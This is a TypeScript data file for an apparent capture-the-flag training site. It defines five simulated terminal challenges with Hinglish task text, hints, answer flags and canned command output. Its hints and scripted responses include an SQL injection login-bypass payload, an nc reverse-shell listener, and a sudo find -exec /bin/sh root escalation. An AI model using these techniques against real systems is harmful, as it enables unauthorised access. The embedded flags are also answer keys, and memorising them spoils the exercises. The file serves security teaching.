export type ChallengeCategory = 'All Challenges' | 'Kali Linux' | 'Web Security' | 'Networking' | 'PrivEsc';

export interface CtfChallenge {
  id: string;
  code: string;
  title: string;
  category: Exclude<ChallengeCategory, 'All Challenges'>;
  difficulty: 'Easy' | 'Medium' | 'Hard';
  xp: number;
  summary: string;
  task: string;
  hint: string;
  flag: string;
  initialPrompt: string;
  initialOutput: string;
  quickCommands: string[];
  resolveCommand: (
    cmd: string,
    state: { escalated: boolean; scanned: boolean; discovered: boolean }
  ) => { output: string; nextState?: Partial<{ escalated: boolean; scanned: boolean; discovered: boolean }> };
}

export const CTF_CHALLENGES: CtfChallenge[] = [
  {
    id: 'ch-01',
    code: 'Challenge 01',
    title: 'Hidden Root Flag',
    category: 'Kali Linux',
    difficulty: 'Easy',
    xp: 200,
    summary: 'Kali terminal mein `/root` directory explore karke hidden flag file dhoondho.',
    task: 'Tumhe target machine par access mila hai. Kali Linux terminal ka use karke `/root/` secret folder mein jao aur hidden flag file ko `cat` command se padho!',
    hint: '`ls -la` chalao hidden files dekhne ke liye, phir `sudo ls -la /root` aur `sudo cat /root/flag.txt` try karo.',
    flag: 'FLAG{KALI_ROOT_ACCESS_SUCCESS_2027}',
    initialPrompt: 'kali@hackingwithaijtnib:~$',
    initialOutput: 'Authorized terminal session ready. Try "whoami", "ls -la", ya "sudo cat /root/flag.txt".',
    quickCommands: ['whoami', 'ls -la', 'sudo ls -la /root', 'sudo cat /root/flag.txt'],
    resolveCommand: (raw) => {
      const c = raw.trim().toLowerCase();
      if (c === 'whoami') return { output: 'kali' };
      if (c === 'ls' || c === 'ls -la') {
        return {
          output: `total 24\ndrwxr-xr-x 2 kali kali 4096 Jan 01 10:00 .\ndrwxr-xr-x 3 root root 4096 Jan 01 09:30 ..\n-rw-r--r-- 1 kali kali  220 Jan 01 09:30 .bash_logout\n-rw-r--r-- 1 kali kali 3526 Jan 01 09:30 .bashrc\n-rwxr-xr-x 1 root root  142 Jan 01 10:00 hint.txt`,
        };
      }
      if (c === 'cat hint.txt') {
        return { output: 'Tip: Check /root/ directory using sudo privileges!' };
      }
      if (c === 'sudo ls -la /root' || c === 'sudo ls /root') {
        return {
          output: `total 12\n-rw-r----- 1 root root 32 Jan 01 10:15 flag.txt`,
        };
      }
      if (c === 'sudo cat /root/flag.txt') {
        return { output: 'FLAG{KALI_ROOT_ACCESS_SUCCESS_2027}' };
      }
      if (c === 'cat /root/flag.txt') {
        return { output: 'cat: /root/flag.txt: Permission denied (Try with sudo!)' };
      }
      return { output: `Unknown command "${raw}". Try: whoami, ls -la, sudo ls -la /root, sudo cat /root/flag.txt` };
    },
  },
  {
    id: 'ch-02',
    code: 'Challenge 02',
    title: 'Nmap Port Recon',
    category: 'Networking',
    difficulty: 'Medium',
    xp: 250,
    summary: 'Simulated target IP 192.168.1.100 ko scan karo aur HTTP port ka flag nikaalo.',
    task: 'Target `192.168.1.100` par `nmap -sV 192.168.1.100` chala kar open ports dhoondho, phir hidden web port par `curl` bhej kar flag nikaalo.',
    hint: 'Pehle `nmap -sV 192.168.1.100` chalao, phir `curl http://192.168.1.100:8080/flag.txt` run karo.',
    flag: 'FLAG{NMAP_RECON_PORT_8080}',
    initialPrompt: 'kali@hackingwithaijtnib:~$',
    initialOutput: 'Target scope: 192.168.1.100. Run nmap scan to discover open services.',
    quickCommands: ['nmap -sV 192.168.1.100', 'curl http://192.168.1.100:8080/flag.txt'],
    resolveCommand: (raw) => {
      const c = raw.trim().toLowerCase();
      if (c.startsWith('nmap') && c.includes('192.168.1.100')) {
        return {
          output: `Starting Nmap 7.95 ( https://nmap.org )\nNmap scan report for 192.168.1.100\nPORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 8.9p1\n80/tcp   open  http    nginx 1.24\n8080/tcp open  http    Python SimpleHTTP (hint: /flag.txt)`,
          nextState: { scanned: true },
        };
      }
      if (c.startsWith('curl') && c.includes('8080')) {
        return {
          output: `HTTP/1.0 200 OK\nContent-Type: text/plain\n\nFLAG{NMAP_RECON_PORT_8080}`,
        };
      }
      if (c.startsWith('curl') && c.includes('192.168.1.100')) {
        return { output: '<html>Welcome to nginx! Check port 8080 for dev server.</html>' };
      }
      return { output: `Try: nmap -sV 192.168.1.100 ya curl http://192.168.1.100:8080/flag.txt` };
    },
  },
  {
    id: 'ch-03',
    code: 'Challenge 03',
    title: 'SQLi Login Bypass',
    category: 'Web Security',
    difficulty: 'Medium',
    xp: 300,
    summary: 'Admin login form ko SQL injection vulnerability exploit karke bypass karo.',
    task: 'Target login endpoint `/api/login` bina prepared statements ke bana hai. `sqli` payload test karke admin authentication bypass karo aur flag nikalo.',
    hint: "Command try karo: `login \"admin' OR '1'='1' --\"`",
    flag: 'FLAG{SQLI_BYPASS_SUCCESS}',
    initialPrompt: 'kali@hackingwithaijtnib:~$',
    initialOutput: 'Connected to vulnerable web lab (http://target.local/login). Run: login "user"',
    quickCommands: ['login "admin"', 'login "admin\' OR \'1\'=\'1\' --"'],
    resolveCommand: (raw) => {
      const c = raw.trim();
      const lc = c.toLowerCase();
      if (lc.startsWith('login')) {
        if (lc.includes("or '1'='1") || lc.includes('or 1=1')) {
          return {
            output: `Query: SELECT * FROM users WHERE user='admin' OR '1'='1' --'\nSUCCESS! Logged in as Admin (hwa_admin)!\nFLAG{SQLI_BYPASS_SUCCESS}`,
          };
        }
        return {
          output: `Query: SELECT * FROM users WHERE user='${c.replace(/^login\s*/i, '')}' AND pass='***'\nERROR: Invalid credentials. Try SQL injection!`,
        };
      }
      return { output: `Try: login "admin' OR '1'='1' --"` };
    },
  },
  {
    id: 'ch-04',
    code: 'Challenge 04',
    title: 'Base64 Decrypt & Sniff',
    category: 'Networking',
    difficulty: 'Easy',
    xp: 200,
    summary: 'Captured transmission packet mein mila Base64 secret decode karo.',
    task: 'Network capture se yeh encoded string mili hai: `RkxBR3tCQVNFNjRfUEFDS0VUX0RFQ09ERUR9`. Terminal mein `base64 -d` ya Sandbox tool use karke asli flag nikaalo!',
    hint: 'Terminal mein type karo: `echo RkxBR3tCQVNFNjRfUEFDS0VUX0RFQ09ERUR9 | base64 -d`',
    flag: 'FLAG{BASE64_PACKET_DECODED}',
    initialPrompt: 'kali@hackingwithaijtnib:~$',
    initialOutput: 'Captured payload saved in packet.b64 -> RkxBR3tCQVNFNjRfUEFDS0VUX0RFQ09ERUR9',
    quickCommands: ['cat packet.b64', 'echo RkxBR3tCQVNFNjRfUEFDS0VUX0RFQ09ERUR9 | base64 -d'],
    resolveCommand: (raw) => {
      const c = raw.trim().toLowerCase();
      if (c === 'cat packet.b64' || c === 'ls') {
        return { output: 'RkxBR3tCQVNFNjRfUEFDS0VUX0RFQ09ERUR9' };
      }
      if (c.includes('base64') && (c.includes('-d') || c.includes('--decode'))) {
        return { output: 'FLAG{BASE64_PACKET_DECODED}' };
      }
      return { output: 'Try: echo RkxBR3tCQVNFNjRfUEFDS0VUX0RFQ09ERUR9 | base64 -d' };
    },
  },
  {
    id: 'ch-05',
    code: 'Challenge 05',
    title: 'Final Boss: Privilege Escalation',
    category: 'PrivEsc',
    difficulty: 'Hard',
    xp: 450,
    summary: 'Sudo misconfiguration exploit karke root access hasil karo aur master flag lo.',
    task: 'Target `10.10.99.7` par full chain chalaao: pehle Nmap scan, phir web shell lo, `sudo -l` dekho, `/usr/bin/find` se root ban kar `FLAG{PRO_HACKER_2027}` capture karo!',
    hint: 'Order: `nmap -sV 10.10.99.7` → `nc -lvnp 4444` → `sudo -l` → `sudo find . -exec /bin/sh \\; -quit` → `cat /root/root.txt`',
    flag: 'FLAG{PRO_HACKER_2027}',
    initialPrompt: 'kali@hackingwithaijtnib:~$',
    initialOutput: 'Final Boss Target: megacorp-prod (10.10.99.7). Start with nmap -sV 10.10.99.7',
    quickCommands: [
      'nmap -sV 10.10.99.7',
      'nc -lvnp 4444',
      'sudo -l',
      'sudo find . -exec /bin/sh \\; -quit',
      'cat /root/root.txt',
    ],
    resolveCommand: (raw, state) => {
      const c = raw.trim().toLowerCase();
      if (c.startsWith('nmap') && c.includes('10.10.99.7')) {
        return {
          output: `PORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 8.9p1\n80/tcp   open  http    Apache 2.4.52\n8080/tcp open  http    Werkzeug Python (/dev-console vulnerable!)`,
          nextState: { scanned: true },
        };
      }
      if (c.includes('nc -lvnp 4444') || c.includes('/dev-console') || c === 'shell') {
        return {
          output: `listening on [any] 4444 ...\nconnect to [10.10.14.3] from [10.10.99.7] 51822\nShell upgraded: www-data@megacorp-prod:/var/www$`,
          nextState: { discovered: true },
        };
      }
      if (c === 'sudo -l') {
        if (!state.discovered) {
          return { output: 'Pehle target shell (www-data) lo: nc -lvnp 4444' };
        }
        return {
          output: `User www-data may run the following commands on megacorp-prod:\n    (ALL) NOPASSWD: /usr/bin/find`,
        };
      }
      if (c.startsWith('sudo find') && c.includes('-exec')) {
        return {
          output: `Escalated to root! # whoami -> root\nAb run karo: cat /root/root.txt`,
          nextState: { discovered: true, escalated: true },
        };
      }
      if (c === 'cat /root/root.txt') {
        if (!state.escalated) {
          return { output: 'cat: /root/root.txt: Permission denied (Requires root privileges!)' };
        }
        return { output: '================================\n  FLAG{PRO_HACKER_2027}\n================================' };
      }
      return { output: 'Follow the chain: nmap -sV 10.10.99.7 -> nc -lvnp 4444 -> sudo -l -> sudo find . -exec /bin/sh \\; -quit -> cat /root/root.txt' };
    },
  },
];
